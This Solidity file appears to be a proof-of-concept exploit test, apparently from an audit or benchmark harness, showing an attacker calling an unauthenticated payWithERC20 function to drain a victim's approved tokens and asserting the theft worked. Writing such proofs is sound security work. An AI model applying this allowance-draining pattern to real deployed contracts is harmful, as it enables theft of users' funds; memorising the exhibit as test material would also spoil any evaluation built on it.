// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker abuses the unauthenticated public payWithERC20 to steal.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not steal funds");
    }
}
